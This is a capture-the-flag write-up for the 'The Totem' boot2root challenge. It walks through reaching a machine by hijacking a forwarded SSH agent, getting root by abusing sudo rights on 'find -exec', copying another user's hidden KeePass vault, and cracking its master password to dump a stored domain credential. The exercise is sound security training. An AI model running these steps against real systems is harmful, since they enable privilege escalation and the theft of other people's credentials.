# The Totem

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | boot2root |
| Points | 100 (13 solves) |
| Flag | `HLB2026{...}` (a password) |

> Chacun possède un objet personnel qui distingue le rêve de la réalité. Trouvez le totem du rêveur ( toma ) et percez son secret pour descendre dans les limbes

Mission *Inception*, level 4, on `m4-dev` (see [Le Rêve Lucide](../le-reve-lucide/) for the map). In the film, a totem is a personal object that tells the dreamer whether they're awake. Here, the dreamer is the user `toma`, and their totem is something on this machine.

## Getting on `m4-dev`

[Kick](../kick/) explains how to reach `m4-dev` as `dev`: an SSH heartbeat from `m4-dev` to `m3-db` forwards an agent for a few seconds, and that agent opens `m4-dev`. The connection has to happen inside that window:

```bash
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.YYYY ssh -tt -A dev@<m4-dev>
```

## From `dev` to root with `find`

`sudo -n -l` lists what `dev` can run with sudo without a password (`-n` fails instead of prompting). One entry:

```text
/usr/bin/find
```

`find` can run commands on the files it finds, with `-exec`. Run through sudo, those commands run as root:

```bash
sudo -n /usr/bin/find /tmp -maxdepth 0 -exec /bin/bash -p -c 'id' \; -quit
# uid=0(root) gid=0(root) groups=0(root)
```

- `find /tmp -maxdepth 0` matches only `/tmp` itself, so the command runs exactly once.
- `-exec ... \;` runs bash as root on that match.
- `-quit` stops `find` right after.

## The totem: a KeePass vault

`toma`'s totem is a hidden KeePass file, `/home/toma/.vault.kdbx`. We copied it with the same root trick to a place we could read:

```bash
sudo -n /usr/bin/find /tmp -maxdepth 0 \
  -exec /bin/bash -p -c 'cp /home/toma/.vault.kdbx /tmp/vault.kdbx; chmod 644 /tmp/vault.kdbx' \
  \; -quit
```

It's a KDBX4 vault (KeePass 2 format, version 4), protected by a master password. We extracted a hash of it that cracking tools understand:

```bash
keepass2john vault.kdbx > vault.hash
```

and recovered the master password, a weak seasonal one (`Summer…`). With it, KeePassXC's command-line tool lists the vault and shows the entries:

```bash
keepassxc-cli ls -q -R vault.kdbx
keepassxc-cli show -q -s --all vault.kdbx 'CORP.C2 - Samba DC'
```

`-s` shows the protected fields, the password included. The entry `CORP.C2 - Samba DC` contains:

```text
Username : toma
Domain   : CORP.C2
Password : <toma's password>
URL      : smb://dc.corp.c2/killswitch
```

The challenge's flag format asked for the password itself, so `toma`'s domain password is the flag. We also checked that the domain controller accepts it, which is the subject of [Limbo](../limbo/).
